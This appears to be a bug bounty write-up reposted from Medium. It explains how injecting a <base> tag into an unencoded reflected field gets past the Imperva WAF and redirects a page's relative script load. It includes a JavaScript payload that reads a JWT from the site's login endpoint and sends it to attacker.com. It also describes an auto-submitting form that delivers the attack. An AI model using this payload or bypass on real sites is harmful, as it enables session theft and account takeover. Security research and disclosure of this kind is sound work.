# XSS via <base> Tag Injection — Bypassing Imperva WAF

- **Source URL:** https://medium.com/@sojitrahiren0/xss-via-base-tag-injection-bypassing-imperva-waf-b348a5226787?source=rss------bug_bounty-5
- **Fetched from:** https://medium.com/feed/@sojitrahiren0
- **Fetched:** 2026-12-10
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/15009 (id 15009)
- **Method:** medium-rss-content readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
\## Summary

While testing the target application at \`[https://www.redacted.com\`](https://www.redacted.com`), I came across an endpoint used for checking service availability at a given address — \`/path/jsp/ajax/file.jsp\`. It accepts a POST request with fields like phone number, address, state, prefecture, and so on. What caught my attention was that the address field (\`Address\`) was being reflected directly into the HTML response without any kind of output encoding. So whatever you put in that field shows up raw in the page source.

Now, naturally the first thing I tried was the usual XSS payloads — \`\<script>alert(1)\</script>\`, \`\<img src=x onerror=…>\`, And every single one got blocked by the Imperva WAF sitting in front of the application. Imperva is pretty good at catching the classic patterns. It looks for \`\<script\`, event handlers, \`javascript:\` URIs, and all the well-known XSS signatures. So straight-up script injection wasn’t going to work here.

But the injection point was still live — HTML was being reflected without encoding, the WAF was just filtering out the dangerous-looking tags. So I started thinking about what HTML elements I could inject that the WAF wouldn’t care about but that could still cause damage.

That’s when I tried \`\<base>\`.

\## The Trick

The \`\<base>\` HTML element is pretty obscure. All it does is tell the browser: “hey, when you see a relative URL on this page, resolve it against this base URL instead of the current one.” It doesn’t execute any code. It doesn’t have event handlers. It looks completely harmless — and that’s exactly why Imperva doesn’t block it.

Here’s why it matters in this case. The response page from this endpoint includes its own JavaScript file loaded with a root-relative path, something like \`\<script src=”/static/js/module.js”>\`. Normally the browser would resolve that against \`[https://www.redacted.com\`](https://www.redacted.com`), so it loads \`[https://www.redacted.com/path/js/module.js\`](https://www.redacted.com/ote_static/js/module.js`). But if I inject \`\<base href=”[https://attacker.com/](https://attacker.com/)">\` earlier in the page, the browser now resolves that same script tag against my domain instead. It goes and fetches \`[https://attacker.com/static/js/module.js\`](https://attacker.com/ote_static/js/module.js`) — a file I fully control — and executes it \*\*in the security context of \`[https://www.redacted.com\`\*\*](https://www.redacted.com`**).

That’s the whole trick. I’m not injecting any script. I’m not using any event handler. I’m just changing where the page’s own existing script tag points to. The WAF never sees anything suspicious because \`\<base href=”…”>\` doesn’t match any of its rules.

\## Exploitation

So I set up my server, created the exact same directory path the page expects (\`/path/js/module.js\`), and dropped in a JavaScript payload. The payload silently calls the application’s own login/token API endpoint with the victim’s cookies included, grabs the JWT from the response, and sends it off to my collector:

\`\`\`javascript

fetch(location.origin + ‘/auth/v1/login’, {

credentials: ‘include’

})

.then(function (r) { return r.text(); })

.then(function (t) {

new Image().src = ‘[https://attacker.com/collect?t='](https://attacker.com/collect?t=') +

encodeURIComponent(t.slice(0, 400));

});

\`\`\`

Now, the endpoint requires a POST request, so I can’t just send someone a link directly. Instead, I created a simple HTML page on my server with a hidden form pre-filled with all the required parameters — the \`mAddress\` field containing the \`\<base>\` payload — and a tiny script that auto-submits the form the moment the page loads. The victim doesn’t need to click anything on the target site. They just visit my page, the form fires, and they land on the redacted.com response page that now has the hijacked base URL. The browser pulls my JS, executes it under the redacted.com origin, calls the token endpoint with the victim’s session, and I get their JWT.

From the victim’s perspective, they clicked a link and saw what looks like a normal redacted.com page. Behind the scenes, their token is already gone.

\## Why This Works Despite the WAF

Imperva’s rules are signature-based. They’re looking for patterns that are known to be dangerous — \`\<script>\`, \`onerror=\`, \`onload=\`, \`javascript:\`, and so on. The \`\<base>\` tag doesn’t match any of those patterns. It doesn’t contain executable code. It doesn’t trigger any events. All it does is change a URL resolution behavior, which is something the WAF doesn’t consider a threat. But when you combine that with a page that loads scripts via relative paths, it becomes just as powerful as a direct \`\<script>\` injection.

This is a documented technique — PortSwigger covers it under “dangling markup injection” and OWASP mentions \`\<base>\` hijacking as well. It’s one of those edge cases that WAFs consistently miss because the payload itself looks benign.

\## Impact

The end result is arbitrary JavaScript execution in the origin of \`[https://www.redacted.com\`](https://www.redacted.com`). An attacker can steal JWTs and session tokens, make authenticated API calls on behalf of the victim, access personal data, billing information, and order history, or rewrite the page content to phish credentials — all from a single link click. No interaction with any redacted.com UI element is required.
